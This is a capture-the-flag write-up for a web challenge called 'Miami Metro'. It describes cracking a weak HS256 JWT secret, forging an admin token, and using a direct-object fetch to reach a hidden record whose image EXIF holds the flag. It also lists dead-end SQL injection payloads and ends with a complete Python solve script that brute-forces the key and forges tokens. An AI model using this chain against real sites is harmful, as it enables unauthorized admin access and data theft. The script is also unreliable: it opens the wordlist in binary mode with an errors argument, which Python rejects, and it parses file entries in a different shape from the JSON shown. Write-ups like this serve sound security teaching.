# Miami Metro

**Event:** L3m0n CTF 2026
**Category:** web
**Flag:** `L3m0n{c2d9f78e94d140e1f946ba1490d4b391}`

---

A live Flask "Miami Metro Employee Portal," no handout, 15-minute instance
TTL. The landing page boasts a "new token-based authentication system" and
drops a pointed hint: "something about Miami Metro doesn't quite add up."

::: spoiler Hint 1
The portal issues real JWTs. "New" and "secure" are two different claims.
:::

::: spoiler Hint 2
Getting `role: admin` is only step one. The admin panel hands you something
flag-shaped - read what it says underneath before you submit it.
:::

## Recon

`/robots.txt` disallows `/admin`. `/static/js/main.js` says tokens live in
`localStorage` and ride in an `Authorization: Bearer` header - so this is JWT
auth, not cookies. The API surface, from the scripts plus a wordlist sweep:

```
POST /api/register         POST /api/login
GET  /api/me                GET  /api/team
GET  /api/announcements     GET  /api/profile/files
GET  /api/admin/overview    GET  /api/admin/employees
GET  /api/admin/employees/<id>
GET  /api/admin/employees/<id>/files/<fid>[/download]
```

Registering gives a plain `role: user` account; every `/api/admin/*` route
answers `403`.

::: tabs
### Dead ends worth naming
- **Mass assignment.** `role`, `roles`, `is_admin`, `is_superuser`,
  `role_id`, `clearance` on register: all ignored, account stays `user`.
- **Duplicate-username takeover.** Registering an existing admin's username
  (even with whitespace/unicode tricks) is refused; login is
  case-sensitive, so `D_Morgan` just creates an unrelated new account.
- **SQLi in login.** Standard `' OR '1'='1` payloads all return the same
  generic denial - the query is parameterized.
- **Header tricks.** `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-For`,
  cookie-borne tokens: none change the `403`.
### The actual bug
A real HS256 JWT comes back on login:
```json
{"sub":7,"username":"...","role":"user","iss":"miami-metro-portal", ...}
```
The signing key is the rockyou word `trustno1`. The server verifies the
signature (wrong key -> `401`) but **trusts the `role` claim for
authorization** and never re-reads it from the database.
:::

```
sub=7 (ours) role=user  -> /api/admin/overview 403
sub=7 (ours) role=admin -> /api/admin/overview 200
sub=1       role=admin, wrong secret -> 401   (signature really is checked)
```

## The flag is one record deeper

`/api/admin/overview` hands back a decoy on a silver platter:

```json
{"flag":"CTF{4dm1n_p4n3l_r34ch3d_bu7_th15_1sn7_17}",
 "note":"are you sure every employee in this department is who their file says they are?"}
```

::: pitfall
That string isn't even `L3m0n{...}` format, which should already be a tell
- but it's tempting to submit the first flag-shaped thing an admin panel
hands you. The note is the actual objective.
:::

The roster lists ids 1-4 and 6-7 - **id 5 is missing**. Fetching it directly:

```json
GET /api/admin/employees/5
{"display_name":"Bay Harbour Butcher","is_hidden":true,
 "bio":"Record archived pending Internal Affairs review...",
 "files":["personal_notes.txt","doakes.jpg"]}
```

::: insight
"Bay Harbour Butcher" is Dexter Morgan's alter ego. The hidden employee
record *is* the forensics analyst already sitting on the roster, just
flagged `is_hidden` and skipped by the listing endpoint - a direct-object
fetch finds it anyway. Its photo attachment carries the real flag in EXIF:

```
exiftool -ImageDescription -s3 doakes.jpg
L3m0n{c2d9f78e94d140e1f946ba1490d4b391}
```
:::

Recovered three ways that agree: raw JPEG EXIF, the JSON base64 body of the
file-download endpoint, and `exiftool` directly.

## Exploit summary

1. Register and log in for a JWT.
2. Crack the HS256 key: `trustno1` (rockyou).
3. Re-sign our own claims with `role: admin`.
4. Fetch hidden record id 5 and its `doakes.jpg` attachment.
5. Flag = that image's EXIF `ImageDescription`.

::: spoiler Show the full solve script
```python
#!/usr/bin/env python3
"""Miami Metro - L3m0nCTF 2026 (Web, id 117) - solve script.

Chain
-----
1. Register + log in. The portal's "new token-based authentication system"
   issues an HS256 JWT (Authorization: Bearer <jwt>).
2. The signing key is the rockyou word 'trustno1' -> crack it from our own token.
3. Forge a JWT with role=admin (the app trusts the claim; it only checks the
   `sub` still resolves to a live user). GET /api/admin/overview -> a DECOY flag
   (CTF{...}) plus a note: "are you sure every employee is who their file says?".
4. The real roster omits user id 5: "Bay Harbour Butcher" (is_hidden, archived
   pending IA review) = Dexter Morgan's alter ego. Only admins can read it.
5. /api/admin/employees/5/files/2 -> doakes.jpg; the flag sits in its EXIF
   ImageDescription.

Usage:  python3 solve.py <instance-url>
"""
import sys, re, json, time, hmac, base64, hashlib
import urllib.request, urllib.error

ROCKYOU = "/path/to/rockyou.txt"


def req(base, method, path, body=None, token=None):
    h = {"Accept": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    data = json.dumps(body).encode() if body is not None else None
    if data:
        h["Content-Type"] = "application/json"
    r = urllib.request.Request(base + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, json.loads(resp.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())


def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")


def crack_hs256(token, wordlist):
    h, p, s = token.split(".")
    signing_input = (h + "." + p).encode()
    sig = base64.urlsafe_b64decode(s + "==")
    with open(wordlist, "rb", errors="ignore") as f:
        for line in f:
            key = line.rstrip(b"\n")
            if hmac.new(key, signing_input, hashlib.sha256).digest() == sig:
                return key
    return None


def resign(payload, key):
    header = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    body = b64u(json.dumps(payload).encode())
    signing_input = header + b"." + body
    sig = b64u(hmac.new(key, signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


base = sys.argv[1].rstrip("/")
uname = "nx_" + str(int(time.time()))
req(base, "POST", "/api/register", {"username": uname, "password": "x", "display_name": "nx"})
_, login = req(base, "POST", "/api/login", {"username": uname, "password": "x"})
token = login["token"]

key = crack_hs256(token, ROCKYOU)
print("key:", key)

h, p, s = token.split(".")
payload = json.loads(base64.urlsafe_b64decode(p + "=="))
payload["role"] = "admin"
admin_token = resign(payload, key)

_, overview = req(base, "GET", "/api/admin/overview", token=admin_token)
print("decoy:", overview["flag"])

_, emp5 = req(base, "GET", "/api/admin/employees/5", token=admin_token)
file_id = next(f["id"] for f in emp5["files"] if f["name"] == "doakes.jpg")
status, img_resp = req(base, "GET", f"/api/admin/employees/5/files/{file_id}/download", token=admin_token)
img = base64.b64decode(img_resp["data"])
open("doakes.jpg", "wb").write(img)

m = re.search(rb"L3m0n\{[0-9a-f]{32}\}", img)
print("FLAG:", m.group(0).decode() if m else "run exiftool on doakes.jpg")
```
:::
